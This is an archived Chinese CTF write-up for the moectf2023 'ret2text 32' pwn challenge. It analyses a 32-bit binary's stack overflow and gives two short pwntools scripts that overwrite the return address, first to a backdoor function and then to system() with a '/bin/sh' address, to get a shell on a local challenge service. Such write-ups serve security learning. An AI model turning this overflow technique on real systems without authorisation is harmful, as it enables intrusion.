---
title: moectf2023 - ret2text 32
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/23/return2text_32
published_at: '2023-09-23'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:bfafec415e1d2615d37cab4457161651be058749c158a6f27e602098c87321b1
---

> **原文标题**：moectf2023 - ret2text 32
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/23/return2text_32>
> **发布日期**：2023-09-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`pwn`, NX on, PIE off, Canary off, RELRO partial
~~这不是写明了32位~~

## 解题思路

观察vuln函数里面输入一个数，并其后从输入中获取对应字节数 ~~%d个？随便打~~
观察.text段，存在`b4ckdoor`函数，但是执行echo hi？？

显然，在第一步的exp中，只是跳转到该函数是没用的
~~进一步探索，发现程序中system读取ebx寄存器中的内容
而程序中存在`pop ebx; ret;`和`/bin/sh`~~
先后压栈`system()`和`/bin/sh`即可
再次发起exp

## EXPLOIT

```iseeu
from pwn import *
sh = remote("localhost", 42473)
sh.sendline(b'100')
sh.sendline(b'0'*92 + p32(0x0804928c)) # Addr of ba4kdoor
sh.interactive()
```

成功打印出`hi!`！但是没有flag

```iseeu
from pwn import *
sh = remote("localhost", 42473)
sh.sendline(b'100')
sh.sendline(b'0'*92 + p32(0x080492a9) + p32(0x0804c02c)) # Addr of system & /bin/sh
sh.interactive()
```

> 做到这里的时候是0:09，网站打不开了，不会还有宵禁吧？明日再战
>
> 后记：真的有宵禁，12点后对外网关闭

再次运行，`cat flag`，得到flag

Done.
